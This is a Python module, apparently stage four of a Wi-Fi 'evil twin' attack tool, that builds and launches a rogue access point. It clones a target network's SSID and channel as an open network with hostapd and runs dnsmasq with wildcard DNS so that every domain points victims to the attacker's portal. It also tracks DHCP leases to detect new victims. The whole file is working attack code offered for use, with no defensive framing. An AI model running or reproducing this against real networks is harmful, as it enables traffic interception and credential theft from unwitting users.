"""
Stage 4: builds and runs the rogue AP (hostapd) + DHCP/DNS server (dnsmasq)
that together form the evil twin.
"""

import os
import subprocess
import time

from common import config
from common.interfaces import set_managed


def write_hostapd_conf(ssid, channel, ap_iface=config.AP_IFACE):
    """
    Clone the target's SSID/channel as an open network (no wpa lines).

    Doesn't set bssid= to the target's real BSSID on purpose - hostapd
    would reprogram the AP card's MAC to match it, and then you'd have two
    radios answering for the same BSSID on the same channel, which is an
    actual collision, not just a visual clone. Using the AP card's own MAC
    avoids that.
    """
    conf = f"""interface={ap_iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel={channel}
auth_algs=1
wmm_enabled=0
"""
    with open(config.HOSTAPD_CONF, "w") as f:
        f.write(conf)
    print(f"[*] Wrote hostapd config to {config.HOSTAPD_CONF}")


def write_dnsmasq_conf(ap_iface=config.AP_IFACE):
    """
    DHCP on our subnet, plus a wildcard DNS entry so every domain resolves
    to our own IP - any http:// request the victim's OS makes ends up at
    the portal. The lease file also lets attack_tool.py notice new devices
    joining, since it updates the moment a client gets an IP.
    """
    conf = f"""interface={ap_iface}
bind-interfaces
except-interface=lo
dhcp-range={config.DHCP_RANGE_START},{config.DHCP_RANGE_END},12h
dhcp-option=3,{config.AP_IP}
dhcp-option=6,{config.AP_IP}
dhcp-leasefile={config.DHCP_LEASE_FILE}
address=/#/{config.AP_IP}
"""
    with open(config.DNSMASQ_CONF, "w") as f:
        f.write(conf)
    print(f"[*] Wrote dnsmasq config to {config.DNSMASQ_CONF}")


class RogueAP:
    """Keeps the hostapd/dnsmasq subprocess handles so they can be stopped cleanly."""

    def __init__(self):
        self.hostapd_proc = None
        self.dnsmasq_proc = None

    def start(self, ssid, channel, ap_iface=config.AP_IFACE):
        """Write the configs, bring the AP interface up, and launch hostapd + dnsmasq. Returns False on failure."""
        write_hostapd_conf(ssid, channel, ap_iface)
        write_dnsmasq_conf(ap_iface)

        print(f"[*] Bringing up {ap_iface} at {config.AP_IP} ({config.AP_SUBNET})...")
        subprocess.run(["ip", "link", "set", ap_iface, "down"], check=True)
        # reset to the card's real MAC in case a previous run left it spoofed
        subprocess.run(["ip", "link", "set", ap_iface, "address", config.AP_IFACE_MAC], check=True)
        subprocess.run(["iw", "dev", ap_iface, "set", "type", "managed"], check=True)
        subprocess.run(["ip", "link", "set", ap_iface, "up"], check=True)
        subprocess.run(["ip", "addr", "flush", "dev", ap_iface], check=True)
        subprocess.run(["ip", "addr", "add", f"{config.AP_IP}/24", "dev", ap_iface], check=True)

        print("[*] Starting hostapd...")
        self.hostapd_proc = subprocess.Popen(
            ["hostapd", config.HOSTAPD_CONF],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
        )
        time.sleep(2)  # give hostapd a moment before dnsmasq binds the interface
        if self.hostapd_proc.poll() is not None:
            print("[!] hostapd exited immediately - check that AP_IFACE supports AP mode "
                  "and no other process (NetworkManager) holds it.")
            return False

        print("[*] Starting dnsmasq...")
        if os.path.exists(config.DHCP_LEASE_FILE):
            os.remove(config.DHCP_LEASE_FILE)  # drop stale leases from a previous run
        self.dnsmasq_proc = subprocess.Popen(
            ["dnsmasq", "--conf-file=" + config.DNSMASQ_CONF, "--no-daemon"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
        )
        time.sleep(1)
        if self.dnsmasq_proc.poll() is not None:
            print("[!] dnsmasq exited immediately - is port 53 free? (see README.md's Setup section)")
            return False

        print(f"[+] Rogue AP '{ssid}' is up on {ap_iface}, channel {channel}, {config.AP_IP}")
        return True

    def stop(self, ap_iface=config.AP_IFACE):
        """Kill hostapd/dnsmasq and restore the AP interface to managed mode."""
        print("[*] Stopping rogue AP...")
        for proc, name in ((self.hostapd_proc, "hostapd"), (self.dnsmasq_proc, "dnsmasq")):
            if proc is not None and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=5)
                except subprocess.TimeoutExpired:
                    proc.kill()
                print(f"[+] {name} stopped.")
        self.hostapd_proc = None
        self.dnsmasq_proc = None
        try:
            set_managed(ap_iface)
        except Exception:
            pass
